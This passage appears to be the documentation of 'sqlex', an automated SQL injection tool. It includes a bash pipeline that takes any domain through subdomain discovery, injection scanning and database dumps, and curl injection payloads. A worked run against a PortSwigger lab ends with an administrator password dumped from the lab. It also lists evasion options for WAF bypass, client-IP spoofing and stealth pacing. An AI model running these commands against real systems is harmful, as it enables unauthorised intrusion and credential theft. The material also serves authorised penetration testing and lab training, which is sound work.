# Dump through Burp proxy (see all traffic in Burp HTTP history)
sqlex -r /tmp/burp-req.txt \
      --proxy http://127.0.0.1:8080 \
      -D shopdb -T users --dump --threads 2

# WAF analysis: route through Burp, pause on each request
sqlex -r /tmp/burp-req.txt \
      --proxy http://127.0.0.1:8080 \
      --delay 1 --skip-urlencode
```

---

### Full Automated Pipeline

End-to-end: domain → confirmed SQLi → dumped credentials.

```sh
#!/usr/bin/env bash
# usage: ./sqlex-pipeline.sh target.com

TARGET="${1:?usage: $0 target.com}"
OUTDIR="./results/$TARGET"
mkdir -p "$OUTDIR"

echo "[1] Subdomains"
subfinder -d "$TARGET" -silent -o "$OUTDIR/subs.txt"
echo "    Found: $(wc -l < "$OUTDIR/subs.txt") hosts"

echo "[2] Live hosts"
httpx -l "$OUTDIR/subs.txt" -silent -mc 200,301,302 \
      -o "$OUTDIR/live.txt"

echo "[3] Crawl for params"
while IFS= read -r host; do
  katana -u "$host" -d 3 -jc -silent 2>/dev/null
done < "$OUTDIR/live.txt" \
  | grep "?" | sort -u > "$OUTDIR/param-urls.txt"
echo "    Param URLs: $(wc -l < "$OUTDIR/param-urls.txt")"

echo "[4] nuclei SQLi scan"
nuclei -l "$OUTDIR/param-urls.txt" \
       -t ~/nuclei-templates/vulnerabilities/ \
       -tags sqli -silent \
       -o "$OUTDIR/nuclei-sqli.txt" 2>/dev/null
grep -oP 'https?://[^\s]+' "$OUTDIR/nuclei-sqli.txt" \
  | sort -u > "$OUTDIR/nuclei-candidates.txt"

echo "[5] sqlex detection pass"
while IFS= read -r url; do
  result=$(sqlex -u "$url" -t BE --batch --random-agent \
                 --current-db --threads 4 2>&1)
  if echo "$result" | grep -q "SUCCESS"; then
    echo "$url" >> "$OUTDIR/confirmed.txt"
    echo "$result" >> "$OUTDIR/confirmed-details.txt"
  fi
done < "$OUTDIR/param-urls.txt"
echo "    Confirmed: $(wc -l < "$OUTDIR/confirmed.txt" 2>/dev/null || echo 0)"

echo "[6] sqlex dump from confirmed targets"
while IFS= read -r url; do
  sqlex -u "$url" --dbs --batch --random-agent --threads 8 2>&1 \
    | tee -a "$OUTDIR/dump.log"
done < "$OUTDIR/confirmed.txt"

echo "[done] Results in $OUTDIR/"
```

---

## Worked Example: A Live Lab End to End

A full run against a real target, from "here is a URL" to data in hand. The target is a
PortSwigger Web Security Academy lab — a product filter with an injectable `category`
parameter, an Oracle back-end, and a credentials table whose name is randomised per lab
instance. The complete transcript, the ground-truth cross-check and the fixes it forced
are in [`lab-writeup/writeups/LAB-20.md`](../lab-writeup/writeups/LAB-20.md).

**1. Confirm by hand first.** One quote and two conditions tell you whether it is worth a
scan at all, and which direction the true/false split runs in:

```sh
B="https://target.example/filter?category="
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "${B}Pets'"          # 500  2495
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "${B}Pets'+AND+1=1--" # 200  9008
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "${B}Pets'+AND+1=2--" # 200  3970
```

**2. Detect and fingerprint.** No `--dbms`, no `-t`, no anchors — let it choose:

```sh
sqlex -u "https://target.example/filter?category=Pets" -b --flush-session --threads 8 \
      --banner --current-user --current-db
```

```
[SUCCESS] 'category' is vulnerable
  Backend  : Oracle
  Technique: boolean-based blind
  Title    : OR boolean-based blind - WHERE or HAVING clause
[INFO] banner: 'Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production'
[INFO] current user: 'PETER'
[INFO] current database: 'PETER'
```

On Oracle, "current database" is the schema owner; that is the name to pass to `-D`.

**3. Walk the schema.** Each step reuses the session, so detection is not repeated:

```sh
sqlex -u "https://target.example/filter?category=Pets" -b --threads 8 -D PETER --tables
sqlex -u "https://target.example/filter?category=Pets" -b --threads 8 \
      -D PETER -T USERS_XRVGLY --columns --count
```

**4. Dump only what you need.** Naming columns with `-C` is not cosmetic — blind
extraction costs roughly one request per bit, so dumping three columns instead of two is
50% more traffic:

```sh
sqlex -u "https://target.example/filter?category=Pets" -b --threads 8 \
      -D PETER -T USERS_XRVGLY -C USERNAME_TPESVP,PASSWORD_TZWTGJ --dump \
      --report report.md
```

```
[INFO] dumping table 'PETER.USERS_XRVGLY' (3 rows)
+-----------------+----------------------+
| USERNAME_TPESVP | PASSWORD_TZWTGJ      |
+-----------------+----------------------+
| administrator   | iwbhmukch2yrzunp6a0t |
...
```

Rows also land in a CSV under the session directory, and `--report` writes a
submission-ready markdown finding.

**5. Re-run costs nothing.** Without `--flush-session` the same dump replays from the
session file in a handful of requests, which is the cheap way to get the table back after
you have closed the terminal.

### Notes for remote targets

- **Threads.** `--threads 8` against an internet target ran at roughly 4 requests per
  second here — latency, not the tool, is the limit. Use `--delay`/`--stealth` where the
  engagement requires pacing.
- **`sqlex` has no UNION *extraction* technique.** `-t` covers boolean, error, time and
  out-of-band; data always comes out by inference. `--union-cols` covers the first step of
  a UNION attack — the column count — and hands you the padded payload, but reading rows
  through that payload is a manual step. A lab written around a UNION attack is still
  solvable end to end, blind; it just costs requests rather than a single crafted query.
- **Reflected input.** If the application echoes the injected value back into the page,
  the true/false pages differ by the payload as well as by the data. `sqlex` handles this
  by classifying each response against the true and false reference pages rather than
  against the original one; if a target is still noisy, pin the comparison explicitly with
  `--string` / `--not-string` / `--code`, or use `--text-only`.
- **`OR`-based vectors invert the intuition.** With `' OR <cond>--`, the page that looks
  like the untouched page is the *false* one. Keep that in mind when picking an anchor
  string by hand.

---

## Flag Reference

### Target

| Flag | Short | Description |
| --- | --- | --- |
| `--url` | `-u` | Target URL |
| `--data` | `-d` | POST body |
| `--cookie` | | Cookie header |
| `--headers` | `-H` | Extra headers (newline-sep `Key: Value`) |
| `--proxy` | | HTTP proxy |
| `--request-file` | `-r` | Raw Burp/curl request file |
| `--bulk-file` | `-m` | One URL per line |

### Detection

| Flag | Default | Description |
| --- | --- | --- |
| `--technique` / `-t` | `BT` | `B` boolean · `E` error · `T` time |
| `--dbms` | | Force DBMS |
| `--level` | `1` | Payload depth 1–5 |
| `--test-parameter` | | Test only this param |
| `--prefix` | | Payload prefix |
| `--suffix` | | Payload suffix |
| `--string` | | True-response string anchor |
| `--not-string` | | False-response string anchor |
| `--code` | | True-response HTTP code |
| `--text-only` | | Text-only comparison |
| `--max-payload-len` | `0` | Skip payloads over N characters (target truncates its query); `0` = no cap |

### Request

| Flag | Default | Description |
| --- | --- | --- |
| `--delay` | `0` | Seconds between requests |
| `--timeout` | `30` | Connection timeout |
| `--time-sec` | `5` | Sleep for time-based |
| `--retries` | `3` | Retry on timeout |
| `--threads` | `1` | Parallel extraction goroutines |
| `--skip-urlencode` | | Raw payloads |
| `--safe-chars` | | Chars exempt from encoding |
| `--random-agent` | | Random UA |
| `--mobile` | | Mobile UA |
| `--follow-redirect` | | `true`/`false` |
| `--force-ssl` | | Force HTTPS |

### Extraction

| Flag | Description |
| --- | --- |
| `--fetch-using` | `greater` / `between` / `in` / `equal` |

### Session

| Flag | Description |
| --- | --- |
| `--flush-session` | Nuke session, restart |
| `--fresh-queries` | Re-extract (keep injection fingerprint) |
| `--session-dir` | Override session path |

### Enumeration

| Flag | Short | Description |
| --- | --- | --- |
| `--banner` | | DBMS version |
| `--current-user` | | DB user |
| `--current-db` | | Current DB name |
| `--hostname` | | Server hostname |
| `--dbs` | | All databases |
| `--tables` | | Tables in `--db` |
| `--columns` | | Columns in `--db`/`--table` |
| `--dump` | | Dump rows |
| `--count` | | Row count only |
| `--db` | `-D` | Target database (default: the current database) |
| `--table` | `-T` | Target table |
| `--col` | `-C` | Columns (comma-sep) |
| `--start` | | First row (1-based) |
| `--stop` | | Last row |
| `--union-cols` | | Column count of the vulnerable query (UNION attack step 1) |
| `--union-cols-max` | | Highest width both ramps will probe (default 30) |
| `--union-char` | | Which columns carry string data (step 2; implies `--union-cols`) |
| `--union-value` | | Pin the probe string instead of a random token |
| `--union-dump` | | Read `-T`/`-C` out through the UNION in one request (step 3) |

### Evasion

| Flag | Description |
| --- | --- |
| `--tamper` | Comma-separated tamper scripts, applied left to right |
| `--auto-tamper` | Choose the chain from the detected WAF |
| `--list-tampers` | List all tamper scripts and exit |
| `--identify-waf` | Fingerprint the WAF/IPS in front of the target |
| `--skip-waf` | Skip WAF fingerprinting (saves one request) |
| `--stealth` | Slow, jittered, IP-rotating pacing preset |
| `--delay-jitter` | Random extra delay (0–N seconds) per request |
| `--random-ip` | Spoof client-IP headers per request |

### Out-of-Band

| Flag | Description |
| --- | --- |
| `--oast-server` | Self-hosted interactsh server |
| `--oast-token` | interactsh authorization token |
| `--oast-domain` | Static collaborator domain (manual correlation) |
| `--oast-timeout` | Seconds to wait for a callback (default 25; the startup channel self-test is capped at 12s) |

### Second-Order

| Flag | Description |
| --- | --- |
| `--second-url` | URL fetched and evaluated after each injected request |

### Output

| Flag | Description |
| --- | --- |
| `--output-json` | Append findings as JSON lines |
| `--report` | Write a submission-ready markdown report |
| `--time-samples` | Baseline samples for the latency noise model (default 3) |

### Misc

| Flag | Short | Description |
| --- | --- | --- |
| `--batch` | `-b` | Non-interactive |
| `--verbose` | `-v` | 0–6 |
| `--version` | | Print the version and exit |
| `--list-tampers` | | List tamper scripts and exit |
| `--help` | `-h` | Full flag reference |

### Exit codes

| Code | Meaning |
| --- | --- |
| `0` | Injection confirmed |
| `2` | No injectable parameter found |
| `1` | Error |
